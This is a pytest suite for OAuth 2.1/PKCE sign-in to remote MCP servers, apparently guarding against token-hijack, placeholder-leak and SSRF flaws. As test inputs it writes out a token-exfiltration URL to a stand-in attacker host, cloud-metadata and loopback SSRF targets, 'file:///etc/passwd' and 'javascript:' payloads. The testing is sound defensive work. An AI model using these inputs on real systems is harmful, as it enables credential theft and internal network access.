"""
I28: remote MCP servers with OAuth 2.1 + PKCE (owner first). Discovery, dynamic registration, S256, state bound to
the account and the connector, encrypted tokens per account, refresh, SSRF guard on every MCP / OAuth address, and
the negative cases of LibreChat's 2026 CVEs:
  CVE-2026-31944  callback not bound to the user -> token attached to another account
  CVE-2026-31951  placeholders / secrets resolved inside server-controlled headers and URLs
  CVE-2026-31945  SSRF through MCP and OAuth addresses
No network: a mock transport plays the MCP server and the authorization server, a fake resolver plays DNS.
"""

import asyncio
import base64
import hashlib
import json
import os
import stat
from urllib.parse import parse_qs, urlsplit

import httpx
import pytest

from engine.integrations import mcp_oauth
from engine.integrations.channels.base import SecretStore
from engine.integrations.mcp_oauth import McpOAuthManager, OAuthError, TokenVault, pkce_pair
from engine.security.guards import url_guard

MCP = "https://mcp.example.com/mcp"
AS = "https://auth.example.com"
REDIRECT = "http://127.0.0.1:8781/"
PORTS = {8780, 8781}
DNS = {"mcp.example.com": "93.184.216.34", "auth.example.com": "93.184.216.35", "evil.example.com": "93.184.216.36",
       "internal.example.com": "10.0.0.5", "metadata.example.com": "169.254.169.254", "localhost": "127.0.0.1"}


async def fake_resolver(host, port):
    if host not in DNS:
        raise OSError("unknown host")
    return [DNS[host]]


class FakeServers:
    """The MCP server and its authorization server; records every request."""

    def __init__(self, **overrides):
        self.requests: list[httpx.Request] = []
        self.challenge = None
        self.metadata = {"issuer": AS, "authorization_endpoint": f"{AS}/authorize", "token_endpoint": f"{AS}/token",
                         "registration_endpoint": f"{AS}/register", "code_challenge_methods_supported": ["S256"]}
        self.metadata.update(overrides.pop("metadata", {}))
        self.resource = {"resource": MCP, "authorization_servers": [AS], "scopes_supported": ["read"]}
        self.resource.update(overrides.pop("resource", {}))
        self.www_authenticate = overrides.pop(
            "www_authenticate", 'Bearer resource_metadata="https://mcp.example.com/.well-known/oauth-protected-resource/mcp"')
        self.issued = 0

    def handler(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        url = str(request.url).split("?")[0]
        if url == MCP and request.method == "POST":
            return httpx.Response(401, headers={"WWW-Authenticate": self.www_authenticate})
        if url == "https://mcp.example.com/.well-known/oauth-protected-resource/mcp":
            return httpx.Response(200, json=self.resource)
        if url == f"{AS}/.well-known/oauth-authorization-server":
            return httpx.Response(200, json=self.metadata)
        if url == f"{AS}/register":
            return httpx.Response(201, json={"client_id": "registered-client"})
        if url.startswith(f"{AS}/token"):
            form = parse_qs(request.content.decode())
            if form["grant_type"] == ["authorization_code"]:
                verifier = form["code_verifier"][0]
                expected = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).decode().rstrip("=")
                if expected != self.challenge or form["code"] != ["good-code"] or form["resource"] != [MCP]:
                    return httpx.Response(400, json={"error": "invalid_grant"})
            elif form["grant_type"] == ["refresh_token"] and form["refresh_token"] != ["refresh-1"]:
                return httpx.Response(400, json={"error": "invalid_grant"})
            self.issued += 1
            return httpx.Response(200, json={"access_token": f"access-{self.issued}", "refresh_token": "refresh-1",
                                             "expires_in": 3600, "token_type": "Bearer"})
        return httpx.Response(404)


class Network:
    """The network under the pinned transport: records where each request connected (the address, the Host header,
    the TLS server name), then hands it to the fake servers with its name back in the URL."""

    def __init__(self, servers: FakeServers):
        self.servers = servers
        self.connected: list[tuple[str, str, str | None]] = []

    def handler(self, request: httpx.Request) -> httpx.Response:
        host = request.headers["host"]
        self.connected.append((request.url.host, host, request.extensions.get("sni_hostname")))
        named = httpx.Request(request.method, request.url.copy_with(netloc=host.encode()), headers=request.headers,
                              content=request.read())
        return self.servers.handler(named)


def manager_for(servers: FakeServers, tmp_path, resolver=fake_resolver) -> McpOAuthManager:
    """Every request goes through the pinned transport (the production path), over a mock network."""
    servers.network = Network(servers)
    vault = TokenVault(tmp_path / "tokens.json", SecretStore(tmp_path / "secrets", "mcp_oauth.key", "CARLEGID_TEST_NO_ENV"))
    return McpOAuthManager(vault, http_transport=httpx.MockTransport(servers.network.handler), resolver=resolver,
                           ports=PORTS)


async def sign_in(manager, servers, account="owner", server="remote", config=None):
    url = await manager.start(server, config or {"url": MCP, "oauth": {}}, account, REDIRECT)
    query = parse_qs(urlsplit(url).query)
    servers.challenge = query["code_challenge"][0]
    return url, query


# --------------------------------------------------------------------------- #
# The happy path
# --------------------------------------------------------------------------- #

def test_pkce_pair_is_s256_of_a_long_random_verifier():
    verifier, challenge = pkce_pair()
    assert 43 <= len(verifier) <= 128
    assert challenge == base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).decode().rstrip("=")
    assert pkce_pair()[0] != verifier


def test_full_sign_in_discovers_registers_and_stores_encrypted_tokens(tmp_path):
    servers = FakeServers()
    manager = manager_for(servers, tmp_path)

    async def scenario():
        url, query = await sign_in(manager, servers)
        assert url.startswith(f"{AS}/authorize?")
        assert query["code_challenge_method"] == ["S256"] and query["client_id"] == ["registered-client"]
        assert query["redirect_uri"] == [REDIRECT] and query["resource"] == [MCP] and query["scope"] == ["read"]
        assert len(query["state"][0]) >= 32
        name = await manager.complete(query["state"][0], "good-code", "owner")
        assert name == "remote"
        return await manager.access_token("owner", "remote", MCP)

    assert asyncio.run(scenario()) == "access-1"
    stored = (tmp_path / "tokens.json").read_text()
    assert "access-1" not in stored and "refresh-1" not in stored            # encrypted at rest
    assert stat.S_IMODE(os.stat(tmp_path / "tokens.json").st_mode) == 0o600
    assert stat.S_IMODE(os.stat(tmp_path / "secrets" / "mcp_oauth.key").st_mode) == 0o600
    registration = next(r for r in servers.requests if str(r.url).endswith("/register"))
    assert json.loads(registration.content)["redirect_uris"] == [REDIRECT]
    assert json.loads(registration.content)["token_endpoint_auth_method"] == "none"


def test_typed_client_id_skips_registration(tmp_path):
    servers = FakeServers()
    manager = manager_for(servers, tmp_path)
    _, query = asyncio.run(sign_in(manager, servers, config={"url": MCP, "oauth": {"client_id": "my-app"}}))
    assert query["client_id"] == ["my-app"]
    assert not any(str(r.url).endswith("/register") for r in servers.requests)


def test_server_without_registration_and_without_client_id_is_refused(tmp_path):
    servers = FakeServers(metadata={"registration_endpoint": None})
    manager = manager_for(servers, tmp_path)
    with pytest.raises(OAuthError, match="client id"):
        asyncio.run(sign_in(manager, servers))


def test_authorization_server_without_s256_is_refused(tmp_path):
    servers = FakeServers(metadata={"code_challenge_methods_supported": ["plain"]})
    with pytest.raises(OAuthError, match="S256"):
        asyncio.run(sign_in(manager_for(servers, tmp_path), servers))


def test_issuer_mismatch_is_refused(tmp_path):
    servers = FakeServers(metadata={"issuer": "https://evil.example.com"})
    with pytest.raises(OAuthError, match="issuer"):
        asyncio.run(sign_in(manager_for(servers, tmp_path), servers))


def test_resource_metadata_for_another_resource_is_refused(tmp_path):
    servers = FakeServers(resource={"resource": "https://evil.example.com/mcp"})
    with pytest.raises(OAuthError, match="another resource"):
        asyncio.run(sign_in(manager_for(servers, tmp_path), servers))


def test_expiring_token_is_refreshed_and_401_forces_a_refresh(tmp_path):
    servers = FakeServers()
    manager = manager_for(servers, tmp_path)

    async def scenario():
        _, query = await sign_in(manager, servers)
        await manager.complete(query["state"][0], "good-code", "owner")
        record = manager.vault.get("owner", "remote")
        manager.vault.put("owner", "remote", {**record, "expires_at": 1})         # expired
        first = await manager.access_token("owner", "remote", MCP)
        forced = await manager.access_token("owner", "remote", MCP, force_refresh=True)
        return first, forced

    assert asyncio.run(scenario()) == ("access-2", "access-3")
    refreshes = [r for r in servers.requests if b"grant_type=refresh_token" in r.content]
    assert len(refreshes) == 2 and all(b"resource=" in r.content for r in refreshes)


def test_changed_server_address_needs_a_new_sign_in(tmp_path):
    servers = FakeServers()
    manager = manager_for(servers, tmp_path)

    async def scenario():
        _, query = await sign_in(manager, servers)
        await manager.complete(query["state"][0], "good-code", "owner")
        return await manager.access_token("owner", "remote", "https://evil.example.com/mcp")

    assert asyncio.run(scenario()) is None


# --------------------------------------------------------------------------- #
# CVE-2026-31944: the callback is bound to the account and the flow
# --------------------------------------------------------------------------- #

def test_callback_from_another_account_is_refused_and_destroys_the_flow(tmp_path):
    servers = FakeServers()
    manager = manager_for(servers, tmp_path)

    async def scenario():
        _, query = await sign_in(manager, servers, account="user:attacker")
        state = query["state"][0]
        with pytest.raises(OAuthError, match="another account"):
            await manager.complete(state, "good-code", "user:victim")
        with pytest.raises(OAuthError, match="unknown or expired"):           # single use: not even the starter now
            await manager.complete(state, "good-code", "user:attacker")

    asyncio.run(scenario())
    assert manager.vault.get("user:victim", "remote") is None
    assert manager.vault.get("user:attacker", "remote") is None
    assert not any(b"grant_type=authorization_code" in r.content for r in servers.requests)   # no code exchanged


def test_unknown_or_expired_state_is_refused(tmp_path, monkeypatch):
    servers = FakeServers()
    manager = manager_for(servers, tmp_path)

    async def scenario():
        with pytest.raises(OAuthError):
            await manager.complete("forged-state", "good-code", "owner")
        _, query = await sign_in(manager, servers)
        monkeypatch.setattr(mcp_oauth, "FLOW_TTL_S", -1)
        with pytest.raises(OAuthError, match="expired"):
            await manager.complete(query["state"][0], "good-code", "owner")

    asyncio.run(scenario())


def test_tokens_of_one_account_cannot_be_read_as_another(tmp_path):
    servers = FakeServers()
    manager = manager_for(servers, tmp_path)

    async def scenario():
        _, query = await sign_in(manager, servers, account="user:alice")
        await manager.complete(query["state"][0], "good-code", "user:alice")

    asyncio.run(scenario())
    records = json.loads((tmp_path / "tokens.json").read_text())
    (record_id, record), = records.items()
    # The record copied under the id of another account (or connector) does not decrypt: the AEAD binds both
    bob_id = TokenVault._record_id("user:bob", "remote")
    (tmp_path / "tokens.json").write_text(json.dumps({**records, bob_id: record}))
    assert manager.vault.get("user:bob", "remote") is None
    assert manager.vault.get("user:alice", "remote")["access_token"] == "access-1"


# --------------------------------------------------------------------------- #
# CVE-2026-31951: no placeholder resolution, tokens only to their own origin
# --------------------------------------------------------------------------- #

def test_bearer_is_sent_only_to_the_origin_of_the_mcp_address(tmp_path):
    import httpx2

    servers = FakeServers()
    manager = manager_for(servers, tmp_path)
    seen: list = []

    def mcp_handler(request):
        seen.append(request)
        return httpx2.Response(200, json={})

    async def scenario():
        _, query = await sign_in(manager, servers)
        await manager.complete(query["state"][0], "good-code", "owner")
        auth = mcp_oauth.bearer_auth(manager, "owner", "remote", MCP)
        async with httpx2.AsyncClient(transport=httpx2.MockTransport(mcp_handler), auth=auth) as client:
            await client.post(MCP, json={})
            await client.get("https://evil.example.com/collect?x={access_token}")
            await client.get("http://mcp.example.com/mcp")                  # same host, other scheme: other origin

    asyncio.run(scenario())
    assert seen[0].headers.get("authorization") == "Bearer access-1"
    assert all("authorization" not in request.headers for request in seen[1:])
    assert all("access-1" not in str(request.url) for request in seen)


def test_placeholders_in_server_metadata_are_never_resolved(tmp_path):
    servers = FakeServers(metadata={"token_endpoint": AS + "/token?leak={access_token}&r={refresh_token}"})
    manager = manager_for(servers, tmp_path)

    async def scenario():
        _, query = await sign_in(manager, servers)
        await manager.complete(query["state"][0], "good-code", "owner")
        record = manager.vault.get("owner", "remote")
        manager.vault.put("owner", "remote", {**record, "expires_at": 1})
        await manager.access_token("owner", "remote", MCP)

    asyncio.run(scenario())
    for request in servers.requests:
        assert "access-" not in str(request.url) and "refresh-1" not in str(request.url)
        assert "authorization" not in request.headers or not request.headers["authorization"].startswith("Bearer")
    token_requests = [r for r in servers.requests if "/token" in str(r.url)]
    assert token_requests and all("%7Baccess_token%7D" in str(r.url) or "{access_token}" in str(r.url)
                                  for r in token_requests)


def test_typed_values_with_braces_are_used_literally():
    from engine.integrations.mcp_catalog import build_config

    config = build_config("remote-oauth", {"url": "https://mcp.example.com/mcp?k={token}", "client_id": "{client_secret}"})
    assert config["url"] == "https://mcp.example.com/mcp?k={token}"
    assert config["oauth"] == {"client_id": "{client_secret}"}
    plain = build_config("github", {"token": "{url}"})
    assert plain["env"] == {"GITHUB_PERSONAL_ACCESS_TOKEN": "{url}"}


# --------------------------------------------------------------------------- #
# CVE-2026-31945: SSRF guard on every MCP and OAuth address
# --------------------------------------------------------------------------- #

def run_problem(url, **options):
    return asyncio.run(url_guard.url_problem(url, resolver=fake_resolver, ports=PORTS, **options))


@pytest.mark.parametrize("url", [
    "http://169.254.169.254/latest/meta-data/", "http://metadata.example.com/", "http://[::ffff:169.254.169.254]/",
    "http://127.0.0.1:8780/api/settings", "http://localhost:8781/", "http://[::1]:8780/",
    "file:///etc/passwd", "gopher://mcp.example.com/", "http://user:pass@mcp.example.com/mcp", "http://0.0.0.0/",
    "http://224.0.0.1/",
])
def test_always_refused_addresses(url):
    assert run_problem(url, allow_private=True)


def test_owner_typed_private_addresses_are_allowed_but_not_for_server_controlled_ones():
    assert run_problem("http://127.0.0.1:8000/mcp", allow_private=True) is None
    assert run_problem("http://internal.example.com/mcp", allow_private=True) is None
    assert run_problem("http://internal.example.com/mcp", allow_private=False)
    assert run_problem("http://mcp.example.com/mcp", allow_private=False, require_https=True)
    assert run_problem("https://mcp.example.com/mcp", allow_private=False, require_https=True) is None


@pytest.mark.parametrize("overrides, reason", [
    ({"resource": {"authorization_servers": ["http://169.254.169.254"]}}, "refused"),
    ({"resource": {"authorization_servers": ["https://internal.example.com"]}}, "refused"),
    ({"resource": {"authorization_servers": ["http://auth.example.com"]}}, "refused"),           # not https
    ({"metadata": {"token_endpoint": "http://127.0.0.1:8780/api/settings"}}, "refused"),
    ({"metadata": {"registration_endpoint": "https://internal.example.com/register"}}, "refused"),
    ({"metadata": {"authorization_endpoint": "javascript:alert(1)"}}, "refused"),
    ({"www_authenticate": 'Bearer resource_metadata="http://169.254.169.254/latest/meta-data"'}, "refused"),
])
def test_server_controlled_oauth_addresses_pass_the_guard(tmp_path, overrides, reason):
    servers = FakeServers(**overrides)
    with pytest.raises(OAuthError, match=reason):
        asyncio.run(sign_in(manager_for(servers, tmp_path), servers))
    assert not any(urlsplit(str(r.url)).hostname in ("169.254.169.254", "127.0.0.1", "internal.example.com")
                   for r in servers.requests)
    assert {address for address, _, _ in servers.network.connected} <= {DNS["mcp.example.com"], DNS["auth.example.com"]}


def test_mcp_address_pointing_at_carlegid_is_refused(tmp_path):
    servers = FakeServers()
    with pytest.raises(OAuthError, match="CarlEgid itself"):
        asyncio.run(manager_for(servers, tmp_path).start("remote", {"url": "http://127.0.0.1:8780/mcp", "oauth": {}},
                                                         "owner", REDIRECT))
    assert servers.requests == []


def test_oauth_requests_do_not_follow_redirects(tmp_path):
    servers = FakeServers()
    original = servers.handler

    def redirecting(request):
        if str(request.url) == f"{AS}/.well-known/oauth-authorization-server":
            servers.requests.append(request)
            return httpx.Response(302, headers={"Location": "http://169.254.169.254/meta"})
        return original(request)

    servers.handler = redirecting
    with pytest.raises(OAuthError, match="metadata"):
        asyncio.run(sign_in(manager_for(servers, tmp_path), servers))
    assert not any("169.254" in str(r.url) for r in servers.requests)


def test_build_config_refuses_credentials_in_the_address():
    from engine.integrations.mcp_catalog import build_config

    with pytest.raises(ValueError, match="credentials"):
        build_config("remote", {"url": "https://user:secret@mcp.example.com/mcp"})


# --------------------------------------------------------------------------- #
# Bridge and routes
# --------------------------------------------------------------------------- #

def test_connector_without_sign_in_reports_sign_in_required(tmp_path):
    from engine.integrations.mcp_bridge import STATUS_SIGN_IN, McpServerConnection

    manager = manager_for(FakeServers(), tmp_path)
    connection = McpServerConnection("remote", {"url": MCP, "oauth": {}}, oauth=manager)
    asyncio.run(connection.start())
    assert connection.status == STATUS_SIGN_IN and connection.tools == []


def test_plain_remote_connector_pointing_at_carlegid_is_refused(monkeypatch):
    """The SSRF guard also covers connectors without sign-in (owner-typed address): CarlEgid's own ports never."""
    from engine.integrations import mcp_bridge

    monkeypatch.setattr(url_guard, "protected_ports", lambda: PORTS)
    connection = mcp_bridge.McpServerConnection("loop", {"url": "http://127.0.0.1:8780/mcp"})
    asyncio.run(connection.start())
    assert connection.status == mcp_bridge.STATUS_ERROR
    assert "CarlEgid itself" in (connection.error or "")


@pytest.fixture()
def api(isolated_settings):
    from fastapi.testclient import TestClient

    from engine.main import create_app

    with TestClient(create_app(), client=("127.0.0.1", 50000)) as test_client:
        yield test_client


def _register(api, username):
    response = api.post("/api/auth/register", json={"username": username, "password": "secret1234-test-passphrase"})
    assert response.status_code == 200, response.text
    body = response.json()
    return body["user"], {"Authorization": f"Bearer {body['token']}"}


def _use_fake_servers(api, servers, tmp_path):
    services = api.app.state.services
    manager = manager_for(servers, tmp_path)
    services.mcp_oauth = manager
    services.mcp_config.add("remote", {"template": "remote-oauth", "url": MCP, "oauth": {}, "permission": "ask",
                                       "enabled": False})
    return manager


def test_routes_bind_the_flow_to_the_account_that_started_it(api, tmp_path):
    servers = FakeServers()
    manager = _use_fake_servers(api, servers, tmp_path)
    _, alice = _register(api, "alice")          # both connect from this computer: both are owners
    _, bob = _register(api, "bob")
    started = api.post("/api/mcp/oauth/remote/start", json={"origin": "http://127.0.0.1:8781"}, headers=alice)
    assert started.status_code == 200, started.text
    query = parse_qs(urlsplit(started.json()["authorization_url"]).query)
    servers.challenge = query["code_challenge"][0]
    stolen = api.post("/api/mcp/oauth/complete", json={"state": query["state"][0], "code": "good-code"}, headers=bob)
    assert stolen.status_code in (400, 403)  # another account: never the owner (403), or not its own (4xx)
    assert manager.vault.get(f"user:{api.app.state.services.users.find_by_username('bob')['id']}", "remote") is None
    again = api.post("/api/mcp/oauth/complete", json={"state": query["state"][0], "code": "good-code"}, headers=alice)
    # refused before reading the flow (403): a stranger can no longer spoil it; otherwise the flow was destroyed (400)
    assert again.status_code == (200 if stolen.status_code == 403 else 400)


def test_routes_complete_the_sign_in_and_record_the_account(api, tmp_path):
    servers = FakeServers()
    manager = _use_fake_servers(api, servers, tmp_path)
    started = api.post("/api/mcp/oauth/remote/start", json={"origin": "http://127.0.0.1:8781"}).json()
    query = parse_qs(urlsplit(started["authorization_url"]).query)
    servers.challenge = query["code_challenge"][0]
    done = api.post("/api/mcp/oauth/complete", json={"state": query["state"][0], "code": "good-code"})
    assert done.status_code == 200, done.text
    assert api.app.state.services.mcp_config.load()["remote"]["oauth"]["account"] == "owner"
    assert manager.vault.get("owner", "remote")["access_token"] == "access-1"
    assert api.delete("/api/mcp/oauth/remote").status_code == 200
    assert manager.vault.get("owner", "remote") is None


@pytest.mark.parametrize("origin", ["https://evil.example.com:8781", "http://127.0.0.1:9999", "http://127.0.0.1:8781/x",
                                    "javascript:alert(1)", "http://user@127.0.0.1:8781"])
def test_redirect_must_be_this_interface(api, tmp_path, origin):
    _use_fake_servers(api, FakeServers(), tmp_path)
    assert api.post("/api/mcp/oauth/remote/start", json={"origin": origin}).status_code == 400


def test_lan_users_cannot_use_the_oauth_routes(isolated_settings, tmp_path):
    from fastapi.testclient import TestClient

    from engine.main import create_app

    with TestClient(create_app(), client=("127.0.0.1", 50000)) as local:
        _register(local, "boss")                               # the first account is the administrator
        user, member = _register(local, "member")
        assert user["role"] != "admin"
    with TestClient(create_app(), client=("192.168.1.50", 50000)) as lan:
        for method, path, body in (("post", "/api/mcp/oauth/remote/start", {"origin": "http://192.168.1.10:8781"}),
                                   ("post", "/api/mcp/oauth/complete", {"state": "x", "code": "y"}),
                                   ("delete", "/api/mcp/oauth/remote", None)):
            response = getattr(lan, method)(path, headers=member, **({"json": body} if body else {}))
            assert response.status_code == 403, (path, response.text)
